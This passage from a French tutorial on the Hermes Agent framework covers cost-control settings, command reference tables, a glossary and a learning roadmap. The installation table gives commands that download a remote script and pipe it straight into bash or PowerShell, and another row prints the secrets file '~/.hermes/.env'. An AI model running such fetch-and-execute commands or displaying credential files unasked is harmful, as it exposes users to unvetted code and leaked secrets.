      messages: [old_sessions]
      max_tokens: 1000
```

---

## 18.10 Optimisation des coûts

### Budget alerts

```yaml
cost_control:
  daily_budget: 10.00 # USD
  monthly_budget: 200.00
  alerts:
    - threshold: 50%
      action: notify
    - threshold: 80%
      action: notify
    - threshold: 100%
      action: pause # Pause automatique
```

### Auto-scaling down

```yaml
cost_optimization:
  off_hours:
    schedule: "0 20 * * *, 0 8 * * *" # 20h-8h
    action: use_light_model
    light_model: gpt-4o-mini

  weekend:
    action: disable_non_essential
    disabled: [research, analysis]
```

---

## 📝 RÉSUMÉ DU CHAPITRE 18

**Sujets avancés couverts :**

- Routing dynamique
- Fallback de modèles
- Orchestration (pipeline)
- Sous-agents
- Observabilité (logs structurés, métriques)
- Gestion des erreurs (retry, circuit breaker)
- Isolation (Docker, gVisor)
- Permissions granulaires
- Stratégies de contexte
- Optimisation des coûts

---

# 19. COMMANDES ESSENTIELLES

## 19.1 Installation

| Commande                                                      | Fonction                  | Quand l'utiliser         |
| ------------------------------------------------------------- | ------------------------- | ------------------------ | ------------- |
| `curl -fsSL https://hermes-agent.nousresearch.com/install.sh  | bash`                     | Installation Linux/macOS | Premier setup |
| `iex (irm https://hermes-agent.nousresearch.com/install.ps1)` | Installation Windows      | Premier setup            |
| `hermes setup`                                                | Configuration interactive | Après installation       |
| `hermes setup --portal`                                       | Configuration avec OAuth  | Pour éviter les API keys |

---

## 19.2 Lancement

| Commande                        | Fonction                     | Quand l'utiliser      |
| ------------------------------- | ---------------------------- | --------------------- |
| `hermes`                        | Démarrer le chat CLI         | Usage quotidien       |
| `hermes --tui`                  | Démarrer l'interface TUI     | Pour une meilleure UX |
| `hermes gateway start`          | Démarrer la gateway          | Pour Telegram/Discord |
| `hermes gateway start telegram` | Démarrer Telegram uniquement | Usage Telegram        |

---

## 19.3 Arrêt

| Commande              | Fonction                   | Quand l'utiliser |
| --------------------- | -------------------------- | ---------------- |
| `Ctrl+C`              | Interrompre Hermes CLI     | Arrêt manuel     |
| `/stop`               | Stopper une tâche en cours | Dans le chat     |
| `hermes gateway stop` | Arrêter la gateway         | Maintenance      |

---

## 19.4 Mise à jour

| Commande                | Fonction             | Quand l'utiliser                       |
| ----------------------- | -------------------- | -------------------------------------- |
| `hermes update`         | Mettre à jour Hermes | Hebdomadaire ou quand nouvelle version |
| `hermes config migrate` | Migrer la config     | Après mise à jour majeure              |

---

## 19.5 Diagnostic

| Commande                    | Fonction                 | Quand l'utiliser          |
| --------------------------- | ------------------------ | ------------------------- |
| `hermes doctor`             | Diagnostic général       | Problèmes de démarrage    |
| `hermes config check`       | Vérifier configuration   | Erreurs de config         |
| `hermes logs --follow`      | Logs en temps réel       | Debugging                 |
| `hermes logs --level error` | Logs d'erreur uniquement | Trouver la cause d'un bug |
| `hermes usage`              | Usage tokens             | Surveiller les coûts      |
| `hermes mcp list`           | Lister serveurs MCP      | Vérifier MCP              |
| `hermes tools list`         | Lister tools disponibles | Vérifier tools            |
| `hermes skills list`        | Lister skills installés  | Vérifier skills           |

---

## 19.6 Git

| Commande                      | Fonction         | Quand l'utiliser          |
| ----------------------------- | ---------------- | ------------------------- |
| `cd ~/.hermes && git init`    | Initialiser Git  | Pour versionner la config |
| `git add config.yaml SOUL.md` | Ajouter fichiers | Avant commit              |
| `git commit -m "config: ..."` | Commiter         | Après changement validé   |
| `git push`                    | Pusher           | Sauvegarde distante       |

---

## 19.7 Python

| Commande                     | Fonction                  | Quand l'utiliser        |
| ---------------------------- | ------------------------- | ----------------------- |
| `uv pip install -e ".[all]"` | Installer dépendances     | Après clone ou problème |
| `uv pip list`                | Lister packages installés | Vérifier env            |
| `python --version`           | Vérifier Python           | Diagnostic              |

---

## 19.8 Logs

| Commande                     | Fonction             | Quand l'utiliser   |
| ---------------------------- | -------------------- | ------------------ |
| `hermes logs`                | Afficher logs        | Debugging          |
| `hermes logs --follow`       | Logs en temps réel   | Monitorage         |
| `hermes logs --grep "error"` | Filtrer par motif    | Trouver une erreur |
| `hermes logs --tail 100`     | Dernières 100 lignes | Vue rapide         |

---

## 19.9 Environnement

| Commande             | Fonction                  | Quand l'utiliser        |
| -------------------- | ------------------------- | ----------------------- |
| `echo $HERMES_HOME`  | Voir le répertoire Hermes | Savoir où est l'install |
| `cat ~/.hermes/.env` | Voir les variables        | Vérifier secrets        |
| `export VAR=value`   | Définir variable          | Session courante        |

---

## 19.10 Réseau

| Commande                         | Fonction            | Quand l'utiliser  |
| -------------------------------- | ------------------- | ----------------- |
| `curl -I https://api.openai.com` | Tester connectivité | Problème réseau   |
| `ping api.openai.com`            | Tester reachability | Diagnostic réseau |
| `nslookup api.openai.com`        | Tester DNS          | Problème DNS      |

---

## 📝 RÉSUMÉ DU CHAPITRE 19

**Top 10 des commandes à connaître :**

1. `hermes setup` — Configuration
2. `hermes` — Démarrer
3. `hermes update` — Mettre à jour
4. `hermes doctor` — Diagnostic
5. `hermes logs --follow` — Logs
6. `hermes config check` — Vérifier config
7. `hermes usage` — Usage tokens
8. `hermes backup` — Sauvegarder
9. `hermes import` — Restaurer
10. `Ctrl+C` — Arrêter

---

# 20. GLOSSAIRE

| Terme             | Définition                                                                                                  |
| ----------------- | ----------------------------------------------------------------------------------------------------------- |
| **Agent**         | Système IA autonome capable de percevoir, raisonner, agir et apprendre.                                     |
| **LLM**           | Large Language Model — Modèle de langage entraîné sur d'énormes corpus de texte (ex: GPT-4, Claude, Llama). |
| **API**           | Application Programming Interface — Interface permettant à des logiciels de communiquer entre eux.          |
| **MCP**           | Model Context Protocol — Protocole standardisé pour connecter Hermes à des services externes.               |
| **Skill**         | Compétence — Ensemble d'instructions spécialisées guidant Hermes pour une tâche spécifique.                 |
| **Tool**          | Outil — Fonction exécutable que Hermes peut appeler (ex: write_file, execute_command).                      |
| **Context**       | Ensemble des informations envoyées au LLM pour générer une réponse (prompt, historique, tools, etc.).       |
| **Token**         | Unité de texte pour les LLMs (~4 caractères ou 0.75 mot). Les APIs facturent au token.                      |
| **Prompt**        | Demande ou instruction donnée à l'IA.                                                                       |
| **System Prompt** | Prompt initial définissant le comportement de base de l'IA (instructions, personnalité).                    |
| **Embedding**     | Représentation vectorielle d'un texte utilisée pour la recherche sémantique.                                |
| **RAG**           | Retrieval-Augmented Generation — Technique combinant recherche documentaire et génération LLM.              |
| **Routing**       | Mécanisme de redirection vers le modèle ou l'agent le plus approprié.                                       |
| **Fallback**      | Mécanisme de repli vers un modèle secondaire en cas d'échec du modèle principal.                            |
| **Gateway**       | Passerelle de messagerie connectant Hermes à Telegram, Discord, Slack, etc.                                 |
| **Runtime**       | Environnement d'exécution dans lequel Hermes opère.                                                         |
| **Sandbox**       | Environnement isolé pour exécuter du code ou des commandes de manière sécurisée.                            |
| **OAuth**         | Protocole d'autorisation permettant de se connecter sans partager son mot de passe.                         |
| **Webhook**       | Mécanisme permettant à un service de notifier Hermes en temps réel.                                         |
| **Cron**          | Planificateur de tâches exécutant des jobs à des heures programmées.                                        |
| **FTS5**          | Full-Text Search version 5 — Moteur de recherche plein texte de SQLite.                                     |
| **SOUL**          | Fichier de personnalité définissant le comportement global de Hermes.                                       |
| **Profile**       | Configuration isolée permettant d'avoir plusieurs "identités" de Hermes.                                    |
| **Upstream**      | Dépôt officiel du projet (NousResearch/hermes-agent).                                                       |
| **Fork**          | Copie personnelle du dépôt pour personnalisation ou contribution.                                           |

---

# 21. ROADMAP D'APPRENTISSAGE

## 21.1 Niveau 1 — Débutant

### Ce que tu dois savoir

**Compétences :**

- ✅ Installer Hermes
- ✅ Lancer le chat CLI
- ✅ Poser des questions simples
- ✅ Utiliser les tools de base (fichiers, shell)
- ✅ Configurer un modèle IA
- ✅ Comprendre la boucle agentique

**Checklist de validation :**

```
□ Hermes installé et fonctionnel
□ Premier chat réussi ("Bonjour")
□ Tool shell testé (ex: "liste les fichiers")
□ Tool fichiers testé (ex: "crée un fichier test.txt")
□ Modèle configuré (hermes model)
□ Compréhension : agent ≠ chatbot
```

**Ressources :**

- Chapitre 1 : Présentation
- Chapitre 2 : Installation
- Chapitre 6 : Tools (base)

---

## 21.2 Niveau 2 — Autonome

### Ce que tu dois maîtriser

**Compétences :**

- ✅ Configurer Hermes proprement (config.yaml)
- ✅ Utiliser tous les tools intégrés
- ✅ Créer des skills simples
- ✅ Configurer MCP (GitHub, FileSystem)
- ✅ Utiliser la mémoire (mémoriser, rechercher)
- ✅ Créer des automatisations cron simples
- ✅ Rédiger des prompts efficaces
- ✅ Diagnostiquer les problèmes courants

**Checklist de validation :**

```
□ Configuration personnalisée (config.yaml)
□ 5+ skills installés/créés
□ 1+ serveur MCP configuré et fonctionnel
□ 1 automatisation cron active
□ Prompt structuré utilisé (contexte, objectif, etc.)
□ hermes doctor compris et utilisé
□ Backup configuré (hermes backup)
```

**Ressources :**

- Chapitre 4 : Configuration
- Chapitre 7 : Skills
- Chapitre 8 : MCP
- Chapitre 10 : Automatisations
- Chapitre 12 : Prompts
- Chapitre 15 : Diagnostic

---

## 21.3 Niveau 3 — Avancé

### Ce que tu peux commencer à construire

**Compétences :**

- ✅ Créer des skills complexes avec gestion d'erreurs
- ✅ Orchestrer plusieurs agents
- ✅ Configurer le routing de modèles
- ✅ Mettre en place l'observabilité (logs, métriques)
- ✅ Sécuriser proprement (secrets, permissions)
- ✅ Optimiser les coûts et performances
- ✅ Contribuer à Hermes (PR GitHub)

**Projets à réaliser :**

```
□ Assistant personnel complet (tous daily tasks)
□ Agent de recherche automatisé (veille + rapport)
□ Pipeline CI/CD avec Hermes
□ Architecture multi-agent (3+ agents)
□ Dashboard de monitoring (Grafana + Prometheus)
```

**Ressources :**

- Chapitre 11 : Agents spécialisés
- Chapitre 14 : Sécurité
- Chapitre 16 : Optimisation
- Chapitre 17 : Cas pratiques (projets 6-8)
- Chapitre 18 : Niveau avancé

---

## 21.4 Niveau 4 — Expert

### Architecture, automatisation et optimisation

**Compétences :**

- ✅ Concevoir des architectures multi-agent complexes
- ✅ Implémenter du routing dynamique avancé
- ✅ Créer des skills génériques réutilisables
- ✅ Optimiser pour le scale (coût, latence, tokens)
- ✅ Maintenir une installation production-ready
- ✅ Former/finetuner des modèles pour Hermes
- ✅ Étendre Hermes (contributions core)

**Projets à réaliser :**

```
□ Système de production avec 10+ agents
□ Contribution merge dans hermes-agent upstream
□ Skill publié sur le Skills Hub
□ Documentation/tutorial publié pour la communauté
□ Architecture serverless (Modal, Daytona)
□ Intégration MCP custom (serveur personnalisé)
```

**Ressources :**

- Code source : `~/.hermes/hermes-agent/`
- GitHub : NousResearch/hermes-agent
- Discord Hermes : Communauté
- Skills Hub : Partager tes créations

---

## 21.5 Checklist globale

### Progression par niveau

| Compétence         | Niveau 1 | Niveau 2 | Niveau 3 | Niveau 4 |
| ------------------ | -------- | -------- | -------- | -------- |
| Installation       | ✅       | ✅       | ✅       | ✅       |
| Configuration base | ✅       | ✅       | ✅       | ✅       |
| Tools intégrés     | ⚠️       | ✅       | ✅       | ✅       |
| Skills             | ❌       | ✅       | ✅       | ✅       |
| MCP                | ❌       | ⚠️       | ✅       | ✅       |
| Automatisations    | ❌       | ✅       | ✅       | ✅       |
| Multi-agent        | ❌       | ❌       | ⚠️       | ✅       |
| Routing dynamique  | ❌       | ❌       | ⚠️       | ✅       |
| Optimisation       | ❌       | ❌       | ⚠️       | ✅       |
| Contribution       | ❌       | ❌       | ❌       | ✅       |

**Légende :**

- ✅ Maîtrisé
- ⚠️ Notions de base
- ❌ Non requis

---

## 📝 RÉSUMÉ DU CHAPITRE 21

**Roadmap :**

| Niveau       | Durée estimée | Objectif                    |
| ------------ | ------------- | --------------------------- |
| 1 — Débutant | 1-2 jours     | Installation + premiers pas |
| 2 — Autonome | 1-2 semaines  | Usage quotidien autonome    |
| 3 — Avancé   | 1-2 mois      | Architectures, optimisation |
| 4 — Expert   | 3-6 mois      | Production, contribution    |

**Conseil :**

> Ne brûle pas les étapes. Maîtrise chaque niveau avant de passer au suivant. La pratique régulière est plus efficace que le binge learning.

---

# 🎓 CONCLUSION

## Tu as maintenant entre les mains le guide ultime pour Hermes Agent !

### Ce que tu as appris

✅ **Comprendre** — Architecture, composants, boucle agentique  
✅ **Installer** — Toutes plateformes, proprement  
✅ **Configurer** — Models, tools, MCP, skills  
✅ **Utiliser** — Tools, skills, automatisations  
✅ **Sécuriser** — Secrets, permissions, bonnes pratiques  
✅ **Diagnostiquer** — Arbres de dépannage, commandes  
✅ **Optimiser** — Coût, performance, tokens  
✅ **Automatiser** — Cron, gateway, multi-agent

### Prochaines étapes

1. **Pratique** — Mets en œuvre immédiatement
2. **Expérimente** — Crée tes propres skills
3. **Automatise** — Trouve tes tâches répétitives
4. **Partage** — Contribue à la communauté
5. **Apprends** — La documentation évolue, reste à jour

### Ressources officielles

- **Site :** https://hermes-agent.nousresearch.com
- **GitHub :** https://github.com/NousResearch/hermes-agent
- **Discord :** Communauté Hermes
- **Skills Hub :** https://skills.hermes-agent.nousresearch.com
- **Documentation :** https://hermes-agent.nousresearch.com/docs

---

## 📜 REMERCIEMENTS

Ce guide a été créé avec les informations officielles de la documentation Hermes Agent à jour en Août 2026.

**Auteur :** Assistant IA  
**Relecteur :** Utilisateur  
**License :** Partageable, modifiable, attribuable

---

**FIN DU GUIDE ULTIME HERMES AGENT**

_Bon courage dans ton apprentissage !_ 🚀
